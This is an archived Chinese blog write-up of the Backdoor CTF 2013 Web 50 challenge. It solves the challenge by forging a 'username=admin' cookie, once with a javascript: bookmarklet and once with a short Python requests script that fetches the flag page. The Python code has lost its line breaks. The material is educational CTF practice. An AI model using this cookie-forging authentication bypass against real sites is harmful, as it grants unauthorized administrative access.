---
title: Backdoor CTF 2013 Web 50
author: hackfun
blog_name: Hackfun
blog_url: https://hackfun.org/
source_url: https://hackfun.org/2016/08/05/Backdoor-CTF-2013-Web-50
published_at: '2016-08-05'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags:
- backdoor ctf 2013
- ctf
- web
summary: '#0X00-题目0X00 题目 H4x0r,一天早上,为自己的网站搞了一个身份验证系统。他很自然觉得自己搞了一个先进高端的系统,然而我们是知道他是多么”出色的”。成为管理员非常容易，你可以访问这个 链接 [http://hack.bckdr.in/2013-WEB-50/getflag.php]的轻松获取flag。
  #...'
license: 版权归原作者所有
content_hash: sha256:5e0f48924061c920dd60f86a331bf5713c8e37cecb425a913ad424c4aacb0980
---

> **原文标题**：Backdoor CTF 2013 Web 50
> **作者 / 博客**：hackfun（[Hackfun](https://hackfun.org/)）
> **原文链接**：<https://hackfun.org/2016/08/05/Backdoor-CTF-2013-Web-50>
> **发布日期**：2016-08-05 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 0x00 题目

> H4x0r,一天早上,为自己的网站搞了一个身份验证系统。他很自然觉得自己搞了一个先进高端的系统,然而我们是知道他是多么”出色的”。成为管理员非常容易，你可以访问这个[链接](http://hack.bckdr.in/2013-WEB-50/getflag.php)的轻松获取flag。

## 0x01 解题

**姿势一:**

```javascript
javascript:document.cookie="username=admin"
```

![Backdoor-CTF-2013-WEB-50_javascript.gif](https://www.hackfun.org/usr/uploads/2016/08/3484985938.gif)

![Backdoor-CTF-2013-WEB-50_javascript_2.gif](https://www.hackfun.org/usr/uploads/2016/08/1201842075.gif)

**姿势二:**

```python
import requestsdef main():    url = "http://hack.bckdr.in/2013-WEB-50/getflag.php"    cookie = {"username": "admin"}    req = requests.get(url, cookies=cookie)    print(req.text)if __name__ == "__main__":    main()
```

**姿势三:**

![Backdoor-CTF-2013-WEB-50_1.gif](https://www.hackfun.org/usr/uploads/2016/08/2976606842.gif)

![Backdoor-CTF-2013-WEB-50_2.gif](https://www.hackfun.org/usr/uploads/2016/08/3938679779.gif)

![Backdoor-CTF-2013-WEB-50_3.gif](https://www.hackfun.org/usr/uploads/2016/08/1582121683.gif)
